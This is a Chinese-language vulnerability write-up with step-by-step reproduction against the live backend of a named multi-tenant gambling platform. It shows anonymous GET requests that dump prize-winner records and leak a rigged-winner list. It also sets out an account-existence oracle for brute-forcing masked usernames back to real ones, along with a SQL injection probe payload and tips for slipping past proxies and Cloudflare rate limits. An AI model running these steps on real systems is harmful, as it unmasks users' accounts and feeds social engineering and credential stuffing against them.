# gameplat/122体育 kc186 活动命名空间两个 /api/activity/* 接口匿名可读

## 结论
同一主机上两个活动接口在没有鉴权的情况下直接放行（活动命名空间白名单）：

1. `GET /api/activity/getTurntableDetailList?id=<TURNTABLE_ID>&current=<page>&size=<n>`
   → 实时转盘中奖流水：打码账号、中奖金额、毫秒时间戳，可翻页批量拉取。
2. `GET /api/activity/getActivityTurntable?account=<USERNAME>`
   → 抽奖配置，`data.prizeValue`（JSON 字符串）中明文含 `alwaysHitAccount`
   （内定必中账号名单），并泄露 `dayDrawLimit` / `initDrawTimes` / `initDrawAmount`；
   同时该接口对账号做存在性判定，构成稳定账号 oracle。

两者组合：先用 oracle 还原打码账号 → 再用真名读其活动/中奖数据。

## 前置条件
- 目标：gameplat/122体育/CN7 系多租户博彩 SaaS 后端（Spring Boot，`/api/` 前缀），
  域名形如 `kc<license>api.<运营域>`；本例 version=kc186-RELEASE、profile=kc186、license=186。
- 零凭据：无 Cookie / 无 Authorization / 无签名头；**但必须带 `clientType: WEB`**。
- 需要转盘/活动 ID（可从 `/api/activity/list` 匿名取）与任意已存在用户名。
- 本机有系统代理时必须 `curl --noproxy '*'`（Python `requests(trust_env=False)`），
  否则代理页 / Cloudflare 挑战页会造成假 200。
- 只发 GET，间隔 ≥2–3s。

## 复现步骤

### 步骤 1：匿名读取中奖流水
```
GET /api/activity/getTurntableDetailList?id=297&current=1&size=10 HTTP/1.1
Host: <kc186api-host>
clientType: WEB
User-Agent: Mozilla/5.0
```
响应：
```json
{"code":0,"message":"操作成功","data":[
  {"createDatetime":1794200153412,"money":6.0,"account":"dxap****636"},
  {"createDatetime":1794200150466,"money":0.0,"account":"zrrx****414"},
  {"createDatetime":1794200121422,"money":4.0,"account":"bxzs****562"}
]}
```
判据：HTTP 200 + `code=0` + `data` 为数组且 `account` 形如 `xxxx****nnn`。
翻页 `current=1..N`（实测每页 15 条，current=1..6 均可取，样本 90 条）。

### 步骤 2：匿名读取抽奖配置与内定名单
```
GET /api/activity/getActivityTurntable?account=<USERNAME> HTTP/1.1
Host: <kc186api-host>
clientType: WEB
```
响应（节选）：
```json
{"code":0,"data":{
  "id":8,
  "prizeValue":"[{\"id\":1,\"name\":\"iPhone 14 Pro Max\",\"alwaysHitAccount\":\"<n1>,<n2>,<n3>\"},...]",
  "dayDrawLimit":999999999,
  "initDrawTimes":2168,
  "initDrawAmount":173631568.0
}}
```
判据：`data.prizeValue` 内出现 `alwaysHitAccount` 键即内定名单泄露；
`dayDrawLimit=999999999` 表示该抽奖日限被置为不限制。

### 步骤 3：账号存在性 oracle
```
GET /api/activity/getActivityTurntable?account=<已存在用户名>
→ 200 {"code":0,...,"succeed":true}

GET /api/activity/getActivityTurntable?account=<不存在用户名>
→ 200 {"code":400,"message":"用户不存在！","data":null,"succeed":false}
```
注意：
- 看 `body.code/message`，**不要只看 HTTP 状态码**（两种情况都是 200）。
- 大小写不敏感：`<lower>` 与 `<UPPER>` 返回一致。
- 首尾空格被归一：`"<user> "` 与 `"<user>"` 同结果。
- 结合步骤 1 的打码账号（前 4 位 + 后 3 位可见），可对中间段做字符集枚举，
  4 位 = 36^4、2 位 = 36^2 量级，非常廉价。

### 步骤 4：对照与阴性排除
```
# 写端点对照：匿名应 401（本例 86B）
GET /api/activity/click
GET /api/activity/getRedEnvelope
GET /api/activity/drawTurntable
GET /api/activity/drawRedEnvelope
GET /api/mission/apply
→ {"code":401,...}

# 注入对照：account 传 7 个变体（' AND SLEEP(3)-- - 等）
→ 统一 71B {"code":400,"message":"用户不存在！"}，无时延、无 SQL 报错
⇒ 参数化查询，属逻辑越权而非 SQLi。
```
若写端点也回 200，则结论应改为「整站无鉴权」；若注入变体出现时延/报错，
则需另立 SQLi 条目。

## 判据链（全过才算成立）
1. 匿名（无 Cookie/Authorization，仅 clientType）GET 返回 200 + `code=0` + 业务数据非空。
2. 换 `id` / 翻页后数据随之变化，且是真实业务字段（金额、时间戳、打码账号）。
3. 配置接口返回 `prizeValue` 内含 `alwaysHitAccount` 等内部字段。
4. oracle 双向成立：存在账号 200/code=0，不存在账号 200/code=400「用户不存在！」，且大小写/空格归一。
5. 写端点仍 401 → 泄露面局限在活动命名空间，不是整站失守。

## 常见失败原因
- 缺 `clientType: WEB` → 400 或空 body。
- 走系统代理 / fake-ip → 拿到代理页或 CF 挑战页的假 200，务必 `--noproxy '*'`。
- 请求过快 → Cloudflare 1015 / 403，放慢到 2–3s。
- 只判 HTTP 200 不解析 body → 把「用户不存在」全部误判为存在。
- `id` 用了别的租户世代的活动 ID → data 为空或「活动不存在」。

## 影响
- 批量导出平台转盘中奖流水（打码账号 + 金额 + 毫秒时间），可还原真实资金发放节奏与头部中奖账号。
- 泄露抽奖内定名单与限额/累计次数/累计金额等内部运营参数，坐实「内定」与刷量规模，可作为业务欺诈证据。
- 账号 oracle 可把打码账号还原为真名，形成「账号 → 中奖/活动数据」关联，为进一步社工/撞库提供输入。
- 仅只读，无写入与资金转移能力；定级 medium。